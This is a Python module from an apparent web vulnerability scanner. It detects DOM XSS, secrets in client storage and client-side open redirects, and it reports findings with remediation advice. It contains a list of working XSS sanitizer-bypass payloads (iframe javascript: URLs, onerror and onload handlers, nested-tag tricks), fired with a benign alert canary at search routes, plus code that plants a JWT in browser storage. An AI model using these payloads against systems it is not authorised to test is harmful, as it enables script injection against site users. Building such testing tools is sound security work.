"""Client-side attack modules, driven by the headless browser.

DOM XSS (execution-proven when a browser is available), client-side storage
secrets, and JS-triggered open redirects. When no browser is available the
DOM module falls back to static sink/source analysis of the JavaScript the
target itself serves — reported as *suspected* (a lead), never confirmed:
co-occurrence of a source and a sink in a bundle is not execution proof.
"""

from __future__ import annotations

import re
from urllib.parse import quote, urljoin, urlsplit

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding

# DOM XSS sinks: assignments/calls that parse a string as HTML, plus the
# framework escape hatches that explicitly bypass sanitization.
_JS_SINKS = re.compile(
    r"innerHTML|outerHTML|insertAdjacentHTML|document\.write(?:ln)?|"
    r"bypassSecurityTrustHtml|dangerouslySetInnerHTML|v-html|"
    r"\[innerHTML\]|\.html\s*\(", re.I)
# Attacker-controlled sources a DOM sink can be fed from.
_JS_SOURCES = re.compile(
    r"location\.(?:hash|search|href)|URLSearchParams|queryParams|"
    r"document\.(?:URL|referrer|cookie)|window\.name|postMessage|"
    r"route\.snapshot|activatedRoute", re.I)
_SCRIPT_SRC = re.compile(r"<script[^>]+src=[\"']([^\"']+)[\"']", re.I)


_BUNDLE_CACHE: dict[str, list[tuple[str, str]]] = {}


def fetch_js_bundles(client, base: str, max_files: int = 6) -> list[tuple[str, str]]:
    """Same-origin JS the target serves from its index page (bounded, cached
    per target so DOM/header/reflected modules share one download)."""
    base = base.rstrip("/")
    if base in _BUNDLE_CACHE:
        return _BUNDLE_CACHE[base]
    index = client.get(base + "/")
    if index is None:
        return []
    bundles: list[tuple[str, str]] = []
    origin = urlsplit(base).netloc
    for src in _SCRIPT_SRC.findall(index.text or ""):
        url = urljoin(base + "/", src)
        if urlsplit(url).netloc != origin or not urlsplit(url).path.endswith(".js"):
            continue
        if any(url == u for u, _ in bundles):
            continue
        resp = client.get(url)
        if resp is not None and resp.status_code == 200 and resp.text:
            bundles.append((url, resp.text[:2_000_000]))
        if len(bundles) >= max_files:
            break
    # Inline scripts count too.
    inline = re.findall(r"<script(?![^>]+src)[^>]*>(.*?)</script>",
                        index.text or "", re.I | re.S)
    for i, code in enumerate(inline):
        if code.strip():
            bundles.append((f"{base}/#inline-{i}", code[:200_000]))
    _BUNDLE_CACHE[base] = bundles
    return bundles


def js_sink_evidence(bundles: list[tuple[str, str]],
                     field: str | None = None,
                     window: int = 2000) -> dict | None:
    """Find a sink fed by a source (or rendering `field`) in served JS.

    With ``field``: the field name must appear within ``window`` chars of a
    sink — that is the field-to-sink taint link for stored/header XSS.
    Without: a source and a sink must co-occur within ``window`` chars.
    Returns {url, sink, source/field} or None."""
    for url, code in bundles:
        sinks = [(m.start(), m.group(0)) for m in _JS_SINKS.finditer(code)]
        if not sinks:
            continue
        if field:
            for m in re.finditer(re.escape(field), code):
                for pos, sink in sinks:
                    if abs(pos - m.start()) <= window:
                        return {"url": url, "sink": sink, "field": field}
            continue
        sources = [(m.start(), m.group(0)) for m in _JS_SOURCES.finditer(code)]
        for spos, source in sources:
            for pos, sink in sinks:
                if abs(pos - spos) <= window:
                    return {"url": url, "sink": sink, "source": source}
    return None


# Client-side sanitization-bypass payload templates. ``__ZD_JS__`` is the
# JavaScript statement substituted in (canary flag + alert). The set covers
# the shapes naive client-side filters miss: javascript:-URL iframes (the
# classic Angular/DOMPurify-config bypass), event-handler tags, attribute
# breakouts, nested-tag re-formation, and case mangling. Generic technique
# set — no target-specific strings beyond the substituted canary.
SANITIZER_BYPASS_PAYLOADS = [
    '<iframe src="javascript:__ZD_JS__">',
    '<img src=x onerror="__ZD_JS__">',
    '"><svg onload="__ZD_JS__">',
    '<svg onload=__ZD_JS__>',
    '<<iframe>iframe src="javascript:__ZD_JS__">',
    '<ImG src=x OnErRoR="__ZD_JS__">',
    '<math><mtext><script>__ZD_JS__</script>',
    '"><img src=x onerror="__ZD_JS__">',
]

# Canary statement: sets a flag the harness can read back AND calls alert()
# (the execution signal many apps themselves watch). Flag first, so proof
# survives even if alert is intercepted/blocked.
CANARY_JS = "window.__zd_xss_hit=1;alert(`xss`)"
# Inside a javascript:-URL iframe the flag must land on the parent window.
CANARY_JS_PARENT = "parent.__zd_xss_hit=1;alert(`xss`)"


def bypass_payload(template: str, js: str = CANARY_JS) -> str:
    """Substitute the canary JS into a bypass template (parent-window flag
    for javascript:-URL iframe contexts)."""
    if 'src="javascript:' in template:
        js = js.replace("window.__zd_xss_hit", "parent.__zd_xss_hit")
    return template.replace("__ZD_JS__", js)


def _browser_goto(browser, url: str, settle_ms: int = 700,
                  poll_js: str | None = None) -> bool:
    """Navigate the shared browser (duck-typed); fresh document each time so
    SPA hash changes cannot leak the canary flag across probes.

    Payload visits settle 700ms by default (the browser polls the canary
    flag and returns on execution, so positives are faster still; live
    Juice Shop search execution lands ~0.4s after domcontentloaded).
    The old fixed 2s settle made every negative payload visit cost 2s+.
    """
    goto = getattr(browser, "_goto", None) or getattr(browser, "goto", None)
    if goto is None:
        return False
    try:
        return bool(goto(url, settle_ms=settle_ms, fresh=True,
                         poll_js=poll_js))
    except TypeError:
        try:
            return bool(goto(url, fresh=True))
        except TypeError:
            try:
                return bool(goto(url))
            except Exception:
                return False
        except Exception:
            return False
    except Exception:
        return False


def browser_flag(browser) -> bool:
    evaluate = getattr(browser, "evaluate", None)
    if evaluate is None:
        return False
    try:
        return bool(evaluate("window.__zd_xss_hit || 0"))
    except Exception:
        return False


def browser_authenticate(browser, base: str, token: str | None) -> None:
    """Plant a JWT where SPAs look for it (localStorage + token cookie) so
    authenticated client routes render as that user. Best-effort."""
    if not token:
        return
    # Only needs an origin document to plant storage in — no payload
    # execution to wait for, so don't pay a payload-visit settle.
    _browser_goto(browser, base.rstrip("/") + "/", settle_ms=250)
    evaluate = getattr(browser, "evaluate", None)
    if evaluate is None:
        return
    try:
        evaluate(
            "() => { try { localStorage.setItem('token', %r); } catch (e) {}"
            " document.cookie = 'token=' + %r + '; path=/'; }" % (token, token))
    except Exception:
        pass


def browser_visit_payloads(browser, base: str, route_templates: list[str],
                           payloads: list[str] | None = None) -> dict | None:
    """Visit client routes carrying sanitization-bypass payloads; return
    {route, payload} on the first *executed* payload, else None.

    Negative control first: a benign marker on the first route must NOT set
    the canary flag — if it does, the flag is leaking across navigations and
    no execution claim from this browser can be trusted.
    """
    if browser is None or not route_templates:
        return None
    base = base.rstrip("/")
    control = route_templates[0].replace("{payload}", quote("zd-benign-control"))
    if _browser_goto(browser, base + control) and browser_flag(browser):
        return None  # flag leak: proof channel untrustworthy
    for template in route_templates:
        for raw in (payloads or SANITIZER_BYPASS_PAYLOADS[:4]):
            payload = bypass_payload(raw)
            url = base + template.replace("{payload}", quote(payload, safe=""))
            if _browser_goto(browser, url) and browser_flag(browser):
                return {"route": template, "payload": payload, "url": url}
    return None


def csp_allows_inline(csp: str) -> bool:
    """True when a CSP (if any) permits inline script execution."""
    if not csp:
        return True
    directives = {}
    for part in csp.split(";"):
        bits = part.strip().split()
        if bits:
            directives[bits[0].lower()] = bits[1:]
    script = directives.get("script-src", directives.get("default-src"))
    if script is None:
        return True
    return "'unsafe-inline'" in script or "*" in script


@register
class DomXSS(AttackModule):
    name = "dom_xss"
    description = ("DOM XSS: browser-execution proof when a browser is "
                   "available; otherwise static source→sink analysis of "
                   "served JS as a suspected lead.")
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    # Client search routes where a query term is rendered back into the DOM.
    _SEARCH_ROUTES = ["/#/search?q={payload}", "/search?q={payload}",
                      "/#/search?query={payload}"]

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = ctx.client.base_url.rstrip("/")
        if ctx.browser is not None:
            findings = ctx.browser.detect_dom_xss(ctx.surface)
            # Sanitization-bypass set on the search sink: client-side
            # filters that stop <img onerror> often pass javascript:-URL
            # iframes. Visiting with an alert() canary also triggers any
            # app-side execution detection. Execution flag = proof.
            hit = browser_visit_payloads(ctx.browser, base,
                                         self._SEARCH_ROUTES)
            if hit and not any(f.confidence == "confirmed"
                               for f in findings):
                findings.append(Finding(confidence="confirmed",
                    title="DOM XSS — client-side sanitization bypass payload executed in search (confirmed)",
                    severity="high", category="xss",
                    endpoint=base + hit["route"].split("?")[0],
                    description=(
                        f"A sanitization-bypass payload (`{hit['payload']}`) "
                        f"in the search query executed in the browser "
                        f"(canary flag set) via `{hit['route']}` — the "
                        "search term reaches an HTML sink and client-side "
                        "sanitization does not stop active payloads."),
                    remediation="Encode search input on DOM insertion; sanitize with a strict allowlist sanitizer; add Trusted Types.",
                    evidence=Evidence(method="GET", url=hit["url"],
                                      status=None, response_headers={},
                                      response_body="canary flag window.__zd_xss_hit set after bypass payload"),
                    tags=["xss", "dom-xss", "sanitizer-bypass",
                          "executed", "browser"]))
            if findings:
                return findings
        # No browser (or browser found nothing): static analysis ceiling is
        # a lead. Execution was not observed, so never claim confirmed.
        bundles = fetch_js_bundles(ctx.client, base)
        ev = js_sink_evidence(bundles)
        if ev is None:
            return []
        return [Finding(confidence="suspected",
            title="DOM XSS — attacker source reaches HTML sink in served JS (suspected, execution unverified)",
            severity="medium", category="xss", endpoint=base + "/",
            description=(
                f"Served JavaScript ({ev['url']}) reads `{ev['source']}` and "
                f"writes through `{ev['sink']}` in the same code region — a "
                "classic DOM XSS shape. No browser was available to prove "
                "execution, so this is a lead for manual/browser verification."),
            remediation="Encode untrusted data before DOM insertion; avoid innerHTML/bypassSecurityTrustHtml with user input; add Trusted Types.",
            evidence=Evidence(method="GET", url=ev["url"], status=200,
                              response_body=(f"source={ev['source']} "
                                             f"sink={ev['sink']} bundle={ev['url']}")),
            tags=["xss", "dom-xss", "static-analysis"])]


@register
class ClientSecrets(AttackModule):
    name = "client_secrets"
    description = "Secrets leaked in localStorage/sessionStorage/cookies."
    category = "identification-and-authentication"
    owasp = ["A02"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        if ctx.browser is None:
            return []
        pages = [ctx.client.base_url + "/"]
        # A login/register route often drops tokens into storage.
        for p in ("/login", "/register", "/account", "/profile"):
            pages.append(ctx.client.base_url + p)
        return ctx.browser.scan_client_secrets(pages)


@register
class ClientRedirect(AttackModule):
    name = "client_redirect"
    description = "Client-side open redirect via JS navigation."
    category = "broken-access-control"
    owasp = ["A01"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        if ctx.browser is None:
            return []
        return ctx.browser.detect_client_redirect(ctx.surface)
